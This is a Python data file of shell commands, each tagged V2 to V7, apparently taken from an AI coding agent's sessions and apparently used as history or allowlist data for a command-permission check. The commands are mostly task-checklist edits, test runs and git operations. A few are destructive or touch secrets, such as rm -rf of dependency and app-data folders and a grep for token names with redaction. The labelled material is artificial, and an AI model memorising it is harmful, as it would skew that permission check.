    ('python3 - <<\'EOF\' import pathlib def sub(p,a,b): f=pathlib.Path(p);t=f.read_text();assert a in t,(p,a[:50]);f.write_text(t.replace(a,b,1)) h=\'plugins/agent-hub/hooks/rules_inject.py\' sub(h,\'FENCE_LINE = re.compile\',\'\'\'LEAN_DIRECTIVE = """SESSION DIRECTIVE - LEAN MODE: started with AGENT_HUB_LEAN=1 (an account with less usage). Same lanes, gates and safety rules; model and effort per spawn follow r', 'V6'),
    ('cd /tmp/s/050110168482/scratchpad/preview && sed -i.bak \'s#/pub/team-ai/featx/#/pub/app-x-dev/featx/#g\' seed.py && python3 seed.py 2>&1 | tail -7; for p in 13002; do curl -s "http://127.0.0.1:$p/__api/feat-x/listings" | python3 -c "import sys,json; d=json.load(sys.stdin); l=d.get(\'items\',d) if isinstance(d,dict) else d; print(\'feed items:\',len(l))"; done', 'V4'),
    ('sed -i \'\' -E \'s/^- \\[ \\] 2\\.2 /- [x] 2.2 /\' feat-x-seller-vault/tasks.md && echo seller $(grep -c "^- \\[x\\]" feat-x-seller-vault/tasks.md)', 'V2'),
    ("cd /srv/u/Code/agent-hub && git rm -rq plugins/agent-hub-ba/scripts plugins/agent-hub-ba/templates && ls plugins/agent-hub-ba python3 - <<'EOF' import re,pathlib def sub(p,a,b,count=1): f=pathlib.Path(p);t=f.read_text();assert a in t,(p,a);f.write_text(t.replace(a,b,count)) sub('plugins/agent-hub-ba/.claude-plugin/plugin.json','Optional: /ba writes a business document (screens redrawn from s", 'V3'),
    ('for p in 13002 13003; do lsof -tiTCP:$p -sTCP:LISTEN | xargs -r kill; done; sleep 1; cd /srv/u/Code/appx/appx-backend && grep -n "ErrPassDoInvalidListing\\|func validate\\|imageUrl\\|ImageURL\\|HasPrefix" internal/service/pass_do.go | head -30', 'V4'),
    ('cd /tmp/s/050110168482/scratchpad/wt-frontend && G=/tmp/s/050110168482/scratchpad/preview/gate2; (npx prettier --check "{src,tests}/**/*.{ts,tsx,css,mjs}" 2>&1 | tail -n 2; echo "== tsc"; npx tsc --noEmit 2>&1 | tail -n 3; echo "== eslint"; npx eslint . 2>&1 | tail -n 2; echo "== build"; npx vite build --outDir /tmp/s/050110168482/scratchpad', 'V5'),
    ('cd /tmp/s/247235124984/scratchpad && grep -o "@page{[^}]*}" spec/00-mo-ta-req-nguoi-dung.html; python3 - <<\'EOF\' s=open("gen6.py").read() s=s.replace("font-size:9.2pt;line-height:1.32","font-size:8.9pt;line-height:1.28").replace("h1{font-size:20pt","h1{font-size:17pt") open("gen6.py","w").write(s) EOF python3 gen6.py; cd /srv/u/Code/docs/req-2-12/specs && echo page', 'V6'),
    ('cd /tmp/s/477489260859/scratchpad && D=$(cat simid.txt); xcrun simctl location $D set 21.0285,105.8542 2>&1 | tail -1; osascript -e \'tell application "Simulator" to activate\'; sleep 1.5; ./click 0.5 0.588; sleep 15; xcrun simctl io $D screenshot s10.png 2>&1 | tail -1', 'V7'),
    ('perl -pi -e \'s/^- \\[ \\] (1\\.[1-4]) /- [x] $1 /\' tasks.md && perl -pi -e \'s#^ Files: src/cards/callback.ts, src/bot/handlers/edit-task.ts, tests/callback.test.ts, tests/edit-task.test.ts$# Files: src/cards/callback.ts, src/bot/handlers/edit-task.ts, src/config.ts, src/main.ts, tests/callback.test.ts, tests/edit-task.test.ts, tests/config.test.ts, tests/main-wiring.test.ts#\' tasks.md && grep -n "^- ', 'V2'),
    ('git checkout -b feat/feat-x-kho-do 2>&1 | tail -1 && git add README.md cmd internal && git status --porcelain | grep -v "^??" | grep -v "^A \\|^M " ; git status --short | grep -E "^(\\?\\?| M)" | head; git diff --cached --stat | tail -1', 'V3'),
    ('kill 34153; sleep 1; pgrep -fl "tool-x" | cut -c1-120', 'V4'),
    ('/srv/u/fvm/versions/3.41.9/bin/flutter test test/presentation 2>&1 | grep -E "^\\s*[0-9:]+ \\+[0-9]+ -[0-9]+: .*\\[E\\]|Golden|golden|Pixel|test/" | sort -u | head -8', 'V5'),
    ('cd ~/Code/agent-hub && python3 - <<\'E\' def sub(p,a,b,n=1): s=open(p).read(); assert s.count(a)==n,(p,a[:50],s.count(a)); open(p,\'w\').write(s.replace(a,b)) sub(\'tools/v2-manifest.tsv\',"plugins/agent-hub/refs/roles/implement/perf-deps.md\\tPORT\\t","plugins/agent-hub/refs/roles/implement/perf-deps.md\\tPORT+EDIT\\t") sub(\'plugins/agent-hub/refs/roles/implement/perf-deps.md\',"a dependency from a URL or g', 'V6'),
    ('cd /tmp/cmapp && ./d.sh \'{"op":"click","text":"proj/a.txt","wait":1500}\'; ./shot.sh t3', 'V7'),
    ("cd /srv/u/Code/openspec/changes/event-scan-async-job && sed -i '' -E 's/^- \\[ \\] (4\\.3) /- [x] \\1 /' tasks.md && awk '/^## Wave 5/{f=1} /^## Wave 6/{f=0} f' tasks.md | cut -c1-400", 'V2'),
    ('git diff --cached app_host/pubspec.lock | grep -E "^[+-]" | grep -v "^+++\\|^---"; git add map_module/lib/src/presentation/map/cubit/map_cubit.dart map_module/lib/src/presentation/map/cubit/map_state.dart map_module/lib/src/presentation/map/page/map_page.dart map_module/lib/src/presentation/map/page/widgets/map_event_layers.dart map_module/lib/src/presentation/map/widgets/event_marker_renderer.dart', 'V3'),
    ('cd /srv/u/Code/orgx-ftu/deploy/dev-compose && docker ps -a --format \'{{.Names}} {{.Status}}\' | grep -i postgres; docker compose up -d postgres 2>&1 | tail -3; for i in $(seq 1 20); do docker exec ohftu_postgres pg_isready -U postgres >/dev/null 2>&1 && break; sleep 2; done; docker exec ohftu_postgres psql -U postgres -tAc "select datname from pg_database where datname=\'orgdb_ftu_db\'"', 'V4'),
    ('cd /srv/u/Code/appx/appx-frontend && npx vitest run tests/shared/i18n/i18n.test.ts 2>&1 | grep -E "Tests |Snapshots|FAIL"; cd ../openspec/changes/feat-x-categories-home-mode && sed -i \'\' -E \'s/^- \\[ \\] 3\\.3 /- [x] 3.3 /\' tasks.md && grep -c "^- \\[x\\]" tasks.md', 'V5'),
    ('/tmp/cmgr/gate.sh cm-w4-review-diff2.1 cm-w4-review-diff2.2 2>&1 | cut -c1-300', 'V7'),
    ('cd /tmp/s/050110168482/scratchpad/wt-frontend && ln -s /srv/u/Code/appx/appx-frontend/node_modules node_modules && ls node_modules >/dev/null && echo linked', 'V2'),
    ('cd /srv/u/Code/orgx-mobile-nam/map_module && git checkout --theirs lib/src/presentation/map/page/widgets/map_event_layers.dart && F=lib/src/presentation/map/page/widgets/map_event_layers.dart && wc -l $F && grep -n "eventFeatureCollection\\|_eventBadgeLayer\\|_eventPinLayer\\|eventPhotoLayer\\|_eventRouteFilter\\|routeDest\\|layerIds\\|updateGeoJsonSource\\|GeoJsonSource(\\|addLayer\\|_gate\\b\\|_gate\\.', 'V3'),
    ('cd /srv/u/Code/orgx-mobile-new/app_host/ios && open -a Xcode Runner.xcworkspace && echo opened', 'V4'),
    ('git log --oneline -2 | cat; git status --short | head -3; npx pnpm test 2>&1 | tail -6; npx pnpm check-types 2>&1 | tail -2', 'V5'),
    ('Q=/tmp/cmgr/w2; n=0; until [ -s $Q/i-cm-w4-review-diff2.1.json ] && [ -s $Q/i-cm-w4-review-diff2.3.json ]; do sleep 10; n=$((n+1)); [ $n -gt 54 ] && echo "still running" && break; done; /tmp/cmgr/gate.sh cm-w4-review-diff2.1 cm-w4-review-diff2.3 2>&1 | cut -c1-300', 'V7'),
    ('cd /srv/u/Code/appx/openspec/changes && sed -i \'\' -E \'s/^- \\[ \\] 3\\.1 /- [x] 3.1 /\' feat-x-seller-vault/tasks.md && echo seller $(grep -c "^- \\[x\\]" feat-x-seller-vault/tasks.md); grep -E "^- \\[x\\] 4\\.2|^- \\[ \\] 4\\.2" feat-x-categories-home-mode/tasks.md', 'V2'),
    ('git worktree add -b feat/event-map-cluster-nam ../orgx-mobile-nam HEAD 2>&1 | tail -2 && cd ../orgx-mobile-nam && for f in map_module/lib/src/presentation/map/page/widgets/map_event_layers.dart map_module/lib/src/presentation/map/widgets/event_marker_renderer.dart map_module/test/presentation/goldens/event_icon_pin.png map_module/test/presentation/goldens/event_photo_pin.png third_party/maplibre_i', 'V3'),
    ('open -a OrbStack; sleep 15; orb status 2>&1; orb version 2>&1 | head -3', 'V4'),
    ('sed -i \'\' -E \'s/^- \\[ \\] (2\\.1|3\\.2) /- [x] \\1 /\' tasks.md && grep -nE \'^- \\[ \\] \' tasks.md | cut -c1-70 | head -30; cd /srv/u/Code/lark-task-bot && npx tsc --noEmit && npx vitest run 2>&1 | grep -E "Test Files|Tests |FAIL"', 'V5'),
    ('chmod +x /tmp/cmgr/gate.sh; /tmp/cmgr/gate.sh a1.1 a2.1 2>&1 | cut -c1-400', 'V7'),
    ('sed -i \'\' -E \'s/^- \\[ \\] (6\\.1) /- [x] \\1 /\' tasks.md && grep -nE "^## Wave|^- \\[ \\]" tasks.md | cut -c1-90', 'V2'),
    ("cd /srv/u/Code/orgx-backend-nestjs && git checkout -b feat/event-scan-async 2>&1 | tail -1 && git branch --show-current && git log -1 --format='%h %s'; sed -i '' -E 's/^- \\[ \\] (4\\.|5\\.|6\\.|7\\.|8\\.|9\\.|10\\.|11\\.)/&/' /dev/null", 'V3'),
    ('git add -A drizzle && git commit -q -m "Merge origin/main; renumber scan-jobs migration to 0058 main took 0057 for drop_nda_vcs. Co-Authored-By: Claude Sonnet 5.5 <noreply@anthropic.com>" && npx tsc --noEmit 2>&1 | tail -3; npx vitest run src/business/domain/events 2>&1 | tail -4', 'V5'),
    ('cd /srv/u/Code/appx/openspec/changes && sed -i \'\' -E \'s/^- \\[ \\] 7\\.1 /- [x] 7.1 /\' feat-x-categories-home-mode/tasks.md && echo cat $(grep -c "^- \\[x\\]" feat-x-categories-home-mode/tasks.md) todo $(grep -c "^- \\[ \\]" feat-x-categories-home-mode/tasks.md); cat >> ../../.cm-tmp/feat-x-categories-home-mode/rulings.md <<\'EOF\' Ruling: 7.1 e2e \'old listing\' is a DB clone with item_category_', 'V2'),
    ('git commit -q -m "Merge origin/ui/nam into feat/event-map-cluster Take Nam\'s photo layer, zoom scaling, placeholder pins and cover loading; keep clustering (count bubbles, selected-event source), thin pin borders with a blue selected edge, and the iOS cluster option fix. Co-Authored-By: Claude Sonnet 5.5 <noreply@anthropic.com>" && git log --oneline -3 | cat; git status --short | head -3', 'V3'),
    ('cd /srv/u/Code/lark-task-bot && (npx tsc --noEmit && npx vitest run) > .cm-tmp/w5-gate.log 2>&1; echo exit=$?; grep -E "error TS|FAIL|Test Files|Tests " .cm-tmp/w5-gate.log | head -3; rm -f .cm-tmp/v2-w5/progress.yaml; cd openspec/changes/lark-task-bot-v2 && sed -i \'\' -E \'s/^- \\[ \\] 5\\.(1|2) /- [x] 5.\\1 /\' tasks.md && grep -n -E "^- \\[.\\] 5\\." tasks.md', 'V5'),
    ("sed -i '' -E 's/^- \\[ \\] (3\\.4) /- [x] \\1 /' tasks.md && grep -c '^- \\[x\\]' tasks.md; grep -nE '^- \\[ \\] (2\\.1|3\\.2|0\\.[2-5]) ' tasks.md; sed -n '/^## Wave 4/,/^## Wave 5/p' tasks.md | grep -E '^- \\[|Files:' | cut -c1-120", 'V2'),
    ('ls src/__scratch_e2e__ 2>&1 | head -2; git push 2>&1 | tail -1; sleep 5; gh pr view 96 --json mergeable,mergeStateStatus | cat', 'V3'),
    ('cd /tmp/s/050110168482/scratchpad/wt-frontend && npx prettier --check src/main.tsx 2>&1 | tail -n 1; npx tsc --noEmit && echo tsc-ok; npx eslint src/main.tsx 2>&1 | tail -n 3; sed -n 9,10p src/main.tsx | cut -c1-140', 'V5'),
    ('sed -i \'\' -E \'s/^- \\[ \\] (1\\.[1-8]) /- [x] \\1 /\' tasks.md && grep -nE "^- \\[" tasks.md | sed -n 1,10p; sed -n 61,104p tasks.md', 'V2'),
    ('git branch -m feat/feat-x-kho-do tmp/feat-x-kho-do-onhead && git worktree add -q /tmp/s/050110168482/scratchpad/wt-backend -b feat/feat-x-kho-do origin/main 2>&1 | tail -2; cd /tmp/s/050110168482/scratchpad/wt-backend && git cherry-pick tmp/feat-x-kho-do-onhead 2>&1 | tail -4; git status --short | grep -E "^(UU|AA|DU|UD)"', 'V3'),
    ('cd /srv/u/Code/lark-task-bot && grep -n -E \'"include"|"exclude"\' -A3 tsconfig.json | head; npx tsc --noEmit -p . 2>&1 | head -5; echo tsc=$?; grep -n "inflight\\|AppDeps" src/main.ts | head; grep -n "tasks" src/create/executor.ts | head -5', 'V5'),
    ("sed -i '' -E 's/^- \\[ \\] (3\\.[178]) /- [x] \\1 /' tasks.md && grep -nE '^- \\[x\\] 3\\.' tasks.md", 'V2'),
    ("git push -u origin feat/event-map-cluster-nam 2>&1 | tail -4; git log --oneline origin/main..HEAD | wc -l; git log --format='%an' origin/main..HEAD | sort | uniq -c", 'V3'),
    ('npx tsc --noEmit 2>&1 | head -8; echo tsc=$?; grep -n "^import" src/tasks/fields.ts | head; grep -n -E "export (async )?(function|const) (validDate|writeGuids|readTask)" src/bot/handlers/edit-task.ts src/bot/handlers/tasklist.ts', 'V5'),
    ("sed -i '' -E 's/^- \\[ \\] (6\\.[34]) /- [x] \\1 /' tasks.md && grep -c '^- \\[x\\]' tasks.md; sed -n '/^- \\[ \\] 6.5/,/^## Wave 7/p' tasks.md | head -12 | cut -c1-600", 'V2'),
    ('cd /tmp/s/050110168482/scratchpad/wt-frontend && git add -u && git commit -q -F - <<\'EOF\'\nstyle: apply prettier to the Pass do files\n\nCI "Format check" (prettier --check) failed on 11 files of the Pass do change.\nFormatting only; no behaviour change.\n\nCo-Authored-By: Claude Sonnet 5.5 <noreply@anthropic.com>\nEOF\ngit push 2>&1 | tail -1; sleep 90; gh pr checks 89 --repo orgx/appx-frontend 2>&1 | head -4', 'V3'),
    ('npx prettier --check tests/e2e/run-featx-pages.mjs 2>&1 | tail -2; node --check tests/e2e/run-featx-pages.mjs && echo syntax-ok; cd ../appx-backend && export TEST_DATABASE_URL=$(bash /srv/u/Code/_infra/postgres/bin/task-db.sh url appx featx) && go vet ./... 2>&1 | tail -3; echo vet=$?; go test -p 1 $(go list ./... | grep -v internal/migration) 2>&1 | grep -v "no test files" | tail -25', 'V5'),
    ('cd /srv/u/Code/lark-task-bot/openspec/changes/lark-task-bot-v3 && perl -pi -e \'s/^- \\[ \\] 5\\.4 /- [x] 5.4 /\' tasks.md && grep -c "^- \\[x\\]" tasks.md', 'V2'),
    ('cd /srv/u/Code/orgx-backend-nestjs && git checkout -q -b feat/city-street-ward-map origin/main 2>&1 | tail -1; git grep -n "parseWard\\|eventWardSourceEnum\\|reverse_geocode" -- src drizzle | grep -v __tests__ | cut -c1-170', 'V3'),
    ('cd /tmp/s/050110168482/scratchpad/wt-backend && export TEST_DATABASE_URL=$(bash /srv/u/Code/_infra/postgres/bin/task-db.sh url appx featx) && go test -p 1 -count=1 ./internal/repository/... 2>&1 | grep -v "no test files" | tail -5; export TEST_DATABASE_URL=$(bash /srv/u/Code/_infra/postgres/bin/task-db.sh url appx featx-migrate) && go test -p 1 -count=1 ./inter', 'V5'),
    ("cd /srv/u/Code/lark-task-bot/openspec/changes/lark-task-bot-mvp && sed -i '' -E 's/^- \\[ \\] (2\\.2) /- [x] \\1 /' tasks.md && grep -n '^- \\[x\\] 2\\.' tasks.md", 'V2'),
    ('cd /tmp/s/050110168482/scratchpad/wt-frontend && git fetch -q origin && git status --short | head -3; git checkout -q -b feat/feat-x-ui-redesign origin/main && git log --oneline -3 | cat; git log origin/main --oneline | grep -c "feat-x"; grep -n "^## \\|^### " /srv/u/Code/appx/docs/brainstorm/feat-x-ui-redesign/design/DESIGN.md | cut -c1-110 | head -60', 'V3'),
    ('npm run probe:e2e > /tmp/s/934036869532/scratchpad/e2e-full.txt 2>&1; echo exit=$?', 'V5'),
    ('cd /srv/u/Code/lark-task-bot/openspec/changes/lark-task-bot-v2 && sed -i \'\' -E \'s/^- \\[ \\] 3\\.3 /- [x] 3.3 /\' tasks.md && grep -n -E "^- \\[.\\] 3\\." tasks.md', 'V2'),
    ('git remote add origin git@github.com:theanh1810/agent-hub.git && git fetch origin 2>&1 | tail -5; git branch -r; gh repo view theanh1810/agent-hub --json defaultBranchRef,pushedAt -q \'.defaultBranchRef.name+" "+.pushedAt\'; git log --oneline -3 origin/main 2>&1; git merge-base HEAD origin/main 2>&1 | cut -c1-8; git rev-list --left-right --count origin/main...HEAD 2>&1', 'V3'),
    ('npx tsc --noEmit; echo tsc=$?; npx vitest run 2>&1 | grep -E "Test Files|Tests |FAIL"; cd openspec/changes/lark-task-bot-v3 && perl -pi -e \'s/^- \\[ \\] (8\\.1|8\\.2) /- [x] $1 /\' tasks.md && grep -c "^- \\[x\\]" tasks.md; sed -n \'/^- \\[ \\] 8.3/,/^## Wave 9/p\' tasks.md', 'V5'),
    ('sed -i \'\' -E \'s/^- \\[ \\] 4\\.2 /- [x] 4.2 /\' feat-x-categories-home-mode/tasks.md && for c in feat-x-*; do echo $c done=$(grep -c "^- \\[x\\]" $c/tasks.md) open=$(grep -c "^- \\[ \\]" $c/tasks.md); done; grep -nE "^- \\[ \\]" feat-x-categories-home-mode/tasks.md | cut -c1-90', 'V2'),
    ('gh run rerun 48757229246 --repo orgx/appx-frontend --failed 2>&1 | tail -2; sleep 45; gh run view 48757229246 --repo orgx/appx-frontend --json status,conclusion,jobs -q \'.status, (.jobs[] | "\\(.status) \\(.conclusion) \\(.name)")\'', 'V3'),
    ('export PATH=/srv/u/fvm/versions/3.41.9/bin:$PATH && dart analyze lib test 2>&1 | tail -30', 'V5'),
    ('cd /srv/u/Code/orgx-mobile-new && git stash list | head -5; echo "--- status count: $(git status --porcelain | wc -l)"; git diff --stat -- app_host/pubspec.yaml | tail -1; sed -i \'\' -E \'s/^- \\[ \\] (2\\.[12]) /- [x] \\1 /\' /srv/u/Code/openspec/changes/event-map-photo-pins-cluster/tasks.md; grep -nE "^- \\[x\\] 2\\." /srv/u/Code/openspec/changes/event-map-photo-pins-cluster/tasks.md', 'V2'),
    ('git add map_module/lib/src/presentation/map/cubit/map_cubit.dart map_module/lib/src/presentation/map/cubit/map_state.dart; grep -n "ndakey\\|mlkit\\|github_pat" dependency/pubspec.yaml common_ui/pubspec.yaml on_boarding_module/pubspec.yaml app_host/pubspec.yaml | head; git diff HEAD --stat -- dependency app_host/pubspec.yaml | tail -6', 'V3'),
    ('rm test/presentation/zz_pin_preview_test.dart && /srv/u/fvm/versions/3.41.9/bin/flutter test test/presentation/event_marker_golden_test.dart --update-goldens 2>&1 | tail -1; /srv/u/fvm/versions/3.41.9/bin/flutter test test/presentation 2>&1 | tail -1; rm -rf test/presentation/failures; /srv/u/fvm/versions/3.41.9/bin/dart analyze lib/src/presentation/map/widgets 2>&1 | tail -1 pki', 'V5'),
    ("cd /srv/u/Code/lark-task-bot/openspec/changes/lark-task-bot-mvp && grep -n 'Exec: astra' tasks.md | head; sed -i '' 's/Exec: astra/Exec: sonnet/' tasks.md; grep -c 'Exec: astra' tasks.md", 'V2'),
    ('for r in orgx-devops-aws orgx-devops; do cd ~/Code/$r && echo "== $r" && git remote -v | head -1 && git branch --show-current && git status --short | head -5 && git pull --ff-only 2>&1 | tail -3; done', 'V3'),
    ('npm test 2>&1 | grep -E "FAIL|Test Files|Tests " | head -12', 'V5'),
    ('cat > src/business/domain/events/import/__tests__/street-ward.test.ts <<\'E\' import { HANOI_STREET_WARDS } from "@backend/business/domain/events/import/city-street-wards.data"; import { HANOI_WARDS } from "@backend/business/domain/events/import/city-wards"; import { STREET_WARD_MIN_SHARE, streetKey, streetWardCandidates, wardFromStreet, } from "@backend/business/domain/events/import/street-ward";', 'V2'),
    ('git -C . commit --allow-empty -m three', 'V3'),
    ('npx tsc --noEmit 2>&1 | head -3; echo tsc_done; npx vitest run 2>&1 | grep -E "Test Files|Tests |FAIL|Error" | head -5', 'V5'),
    ("sed -i '' -E 's/^- \\[ \\] (2\\.[34]) /- [x] \\1 /' tasks.md && grep -n '^- \\[x\\] 2\\.' tasks.md", 'V2'),
    ("cd ~/Code/tool-x && for c in 1e68417 2ac1e42 5d0c66b de39d76 f681fa4; do git revert --no-edit $c 2>&1 | tail -2; done; git status --short | grep -v '^??'; git log --oneline | head -6", 'V3'),
    ("python3 -B -I -m unittest discover -s tests/tools -p 'test_ba_plugin.py' 2>&1 | tail -8; python3 -B -I -m unittest discover -s tests/tools -p 'test_diagrams_plugin.py' 2>&1 | tail -4; python3 tools/check.py ruleset 2>&1 | tail -8; python3 tools/scrub_check.py 2>&1 | tail -5", 'V5'),
    ("sed -i '' -E 's/^- \\[ \\] (5\\.[34]) /- [x] \\1 /' tasks.md && grep -c '^- \\[x\\]' tasks.md; sed -n '/^## Wave 6/,/^## Wave 7/p' tasks.md | grep -E '^- \\[|Files:' | cut -c1-140", 'V2'),
    ('git checkout HEAD -- app_host/pubspec.yaml && grep -n "ndakey" -B1 -A4 app_host/pubspec.yaml | sed \'s#//[^@ ]*@#//REDACTED@#\'', 'V3'),
    ('npx tsc --noEmit; echo tsc=$?; npx vitest run 2>&1 | grep -E "Test Files|Tests |FAIL"; cd openspec/changes/lark-task-bot-v3 && perl -pi -e \'s/^- \\[ \\] 8\\.3 /- [x] 8.3 /\' tasks.md && grep -c "^- \\[x\\]" tasks.md; grep -c "^- \\[ \\]" tasks.md', 'V5'),
    ('cd /srv/u/Code/appx/openspec/changes && sed -i \'\' -E \'s/^- \\[ \\] 4\\.2 /- [x] 4.2 /\' feat-x-multi-listing-post/tasks.md && grep -c "^- \\[x\\]" feat-x-multi-listing-post/tasks.md; grep -nE "^- \\[ \\] (3\\.1|4\\.1|4\\.2)" feat-x-seller-vault/tasks.md feat-x-categories-home-mode/tasks.md', 'V2'),
    ('export PATH=/srv/u/fvm/versions/3.41.9/bin:$PATH; (cd ../app_localizations && flutter pub get >/dev/null 2>&1; flutter gen-l10n 2>&1 | tail -2); dart run build_runner build --delete-conflicting-outputs 2>&1 | tail -4; dart analyze lib test 2>&1 | grep -E "^\\s+error" | cut -c1-200 | head -15', 'V5'),
    ('sed -i \'\' -E \'s/^- \\[ \\] (2\\.2) /- [x] \\1 /\' event-scan-async-job/tasks.md && grep -nE "^- \\[x\\] 2\\." event-scan-async-job/tasks.md | cut -c1-60', 'V2'),
    ('cd /tmp/s/050110168482/scratchpad/wt-backend && git add internal/transport/http/router.go && GIT_EDITOR=true git cherry-pick --continue 2>&1 | tail -1; go build ./... 2>&1 | head -5; go vet ./... 2>&1 | head -5; echo vet=$?; ls internal/migration/sql | tail -8', 'V5'),
    ("sed -i '' -E 's/^- \\[ \\] (6\\.[12]) /- [x] \\1 /' tasks.md && grep -nE '^- \\[x\\] 6\\.' tasks.md", 'V2'),
    ('(npx tsc --noEmit && npx vitest run) > .cm-tmp/w1-gate.log 2>&1; echo exit=$?; grep -E "error TS|FAIL|Test Files|Tests " .cm-tmp/w1-gate.log | head; grep -n -E "^- \\[ \\] (1\\.[1-5])|^### ?(1\\.[1-5])|^\\s*- \\[ \\] 1\\." openspec/changes/lark-task-bot-v2/tasks.md | head', 'V5'),
    ('sed -i \'\' -E \'s/^- \\[ \\] 2\\.1 /- [x] 2.1 /\' feat-x-pickup-link/tasks.md && echo pickup $(grep -c "^- \\[x\\]" feat-x-pickup-link/tasks.md); awk \'/^- \\[ \\] 3\\.[12]/{p=1} p{print substr($0,1,600)} /^## Wave 4/{exit}\' feat-x-pickup-link/tasks.md', 'V2'),
    ("cd ~/Code/agent-hub && python3 tools/check.py ruleset 2>&1 | tail -15; for d in hooks scripts tools; do python3 -B -I -m unittest discover -s tests/$d -p 'test_*.py' 2>&1 | tail -3; done; python3 tools/scrub_check.py 2>&1 | tail -3; git status --short", 'V5'),
    ('sed -i \'\' -E \'s/^- \\[ \\] 3\\.2 /- [x] 3.2 /\' tasks.md && grep -n -E "^- \\[.\\] 3\\.2" tasks.md', 'V2'),
    ('DRY_RUN=false npm run probe:e2e-actions > .cm-tmp/e2e-actions.log 2>&1; echo exit=$? >> .cm-tmp/e2e-actions.log; tail -40 .cm-tmp/e2e-actions.log | cut -c1-260', 'V5'),
    ('sed -i \'\' -E \'s/^- \\[ \\] (2\\.[3-6]) /- [x] \\1 /\' /srv/u/Code/openspec/changes/event-map-photo-pins-cluster/tasks.md; grep -cE "^- \\[x\\]" /srv/u/Code/openspec/changes/event-map-photo-pins-cluster/tasks.md; sed -n 105,135p /srv/u/Code/openspec/changes/event-map-photo-pins-cluster/tasks.md', 'V2'),
    ('cd /srv/u/Code/appx/appx-backend && git stash list | wc -l; git reflog -3 --date=iso | cat; grep -c "ActivateInquiry" internal/domain/ports.go internal/repository/postgres/application.go internal/service/job.go; grep -rn "func requireSellerView" internal/service | head -2; git status --porcelain | grep -v \'^??\' | wc -l; go build ./... 2>&1 | head -5; echo build_done', 'V5'),
    ('ln -s /srv/u/Code/appx/appx-frontend/node_modules /tmp/s/050110168482/scratchpad/wt-frontend/node_modules; ls -ld /tmp/s/050110168482/scratchpad/wt-frontend/node_modules | cut -c1-120', 'V2'),
    ('sed -i \'\' "201s/isTrue/isFalse/" test/presentation/event_marker_renderer_test.dart && export PATH=/srv/u/fvm/versions/3.41.9/bin:$PATH; flutter test test/presentation > /tmp/s/961608630428/scratchpad/nam_test.log 2>&1; tail -1 /tmp/s/961608630428/scratchpad/nam_test.log | cut -c1-200; grep -E "\\[E\\]$" /tmp/s/961608630428/scratchpad/nam_test.log | sed \'s/^[0-9: +-]*//\' | sort -u | cut -c1-220', 'V5'),
    ("cd /srv/u/Code/openspec/changes/event-map-photo-pins-cluster && sed -i '' -E 's/^- \\[ \\] (4\\.1) /- [x] \\1 /' tasks.md && awk '/^## Wave 5/{f=1} f' tasks.md | cut -c1-330", 'V2'),
    ('npx eslint src/features/appx src/app/\\(dashboard\\)/appx 2>&1 | grep -B3 " error " | head -30; npx tsc --noEmit 2>&1 | head -5; git stash list | head -1; git status --porcelain | head -15; cd ../appx/openspec/changes/feat-x-seller-vault && grep -nE "^- \\[.\\] 2\\.2" -A4 tasks.md | cut -c1-300', 'V5'),
    ('sed -i \'\' -E \'s/^- \\[ \\] (3\\.1|3\\.2) /- [x] \\1 /\' feat-x-medals-flag/tasks.md && echo medals $(grep -c "^- \\[x\\]" feat-x-medals-flag/tasks.md); cd ../../appx-backend && grep -n "Poster" internal/transport/http/pass_do_handler.go | head -8; grep -n "Poster" internal/repository/postgres/pass_do.go | head -8', 'V2'),
    ('DRY_RUN=false timeout 280 npm run probe:e2e-actions > .cm-tmp/e2e-actions.log 2>&1; echo exit=$? >> .cm-tmp/e2e-actions.log; tail -5 .cm-tmp/e2e-actions.log | cut -c1-300', 'V5'),
    ('sed -i \'\' -E \'s/^- \\[ \\] 5\\.1 /- [x] 5.1 /\' feat-x-seller-vault/tasks.md && echo seller $(grep -c "^- \\[x\\]" feat-x-seller-vault/tasks.md)', 'V2'),
    ('npm ci 2>&1 | tail -6', 'V5'),
    ('sed -i \'\' -E \'s/^- \\[ \\] (6\\.1) /- [x] \\1 /\' tasks.md && grep -nE "^- \\[x\\] 6\\." tasks.md | cut -c1-40; grep -n "D2" design.md | head -3; sed -n 36,52p design.md | cut -c1-700', 'V2'),
    ('cd /srv/u/Code/appx/appx-frontend && grep -c "export async function inquireListing\\|export function inquireListing\\|inquireListing" src/features/featx/api/passDoApi.ts; npx tsc --noEmit 2>&1 | head -3; echo tsc_done', 'V5'),
    ('sed -i \'\' -E \'s/^- \\[ \\] (5\\.1) /- [x] \\1 /\' tasks.md && grep -c "^- \\[x\\]" tasks.md', 'V2'),
    ('sed -i \'\' -E \'s/^- \\[ \\] (7\\.1) /- [x] \\1 /\' tasks.md && grep -nE "^- \\[x\\] 7\\." tasks.md | cut -c1-40; cd /srv/u/Code/orgx-backend-nestjs && npx tsc --noEmit 2>&1 | head -4', 'V5'),
    ('cd /srv/u/Code/tool-x; sed -i "5s/.*/import { render, screen, fireEvent, act, waitFor } from \'@testing-library\\/react\'/" src/components/workspace/__tests__/WorkspacePopovers.test.tsx; echo ok', 'V2'),
    ('cd /srv/u/Code/appx/appx-frontend && git stash list | wc -l; git status --porcelain | grep -v \'^??\' | wc -l; grep -c "useSeller" src/features/featx/queries/passDoQueries.ts; grep -c "PassDoSellerTab" src/features/featx/api/passDoApi.ts; git reflog -3 --date=iso | cat; npx tsc --noEmit 2>&1 | head -5', 'V5'),
    ("sed -i '' 's/health_of(/health(/g' /srv/u/Code/tool-x/src-tauri/src/agent/bridge.rs", 'V2'),
    ('/srv/u/fvm/versions/3.41.9/bin/dart analyze lib/src/presentation/map 2>&1 | head -6', 'V5'),
    ('cd ~/Library/Application\\ Support; rm -rf io.github.theanh1810.tool-x com.thuthu.tool-x; ls | grep -iE "signalbox|tool-x"; pgrep -f "Signalbox.app" | wc -l', 'V2'),
    ('sed -i \'\' -E \'s/^- \\[ \\] (7\\.1) /- [x] \\1 /\' openspec/changes/lark-task-bot-mvp/tasks.md && npx tsc --noEmit; echo tsc=$?; npx vitest run 2>&1 | grep -E "Test Files|Tests |FAIL"; grep -n \'^- \\[ \\]\' openspec/changes/lark-task-bot-mvp/tasks.md', 'V5'),
    ('cd /srv/u/Code && rm -rf autofill-spike/node_modules lark-task-bot/node_modules orgx.network_fieldtest/node_modules orgx.network_fieldtest/.next orgx-ftu/node_modules orgx-ftu/.turbo tool-x/node_modules tool-x/dist; df -h / | tail -1; du -sh tool-x/* tool-x/.[!.]* appx/* 2>/dev/null | sort -h | tail -6', 'V2'),
    ('npm run probe:ai 2>&1 | tail -30', 'V5'),
]

HISTORY_ALLOW = [
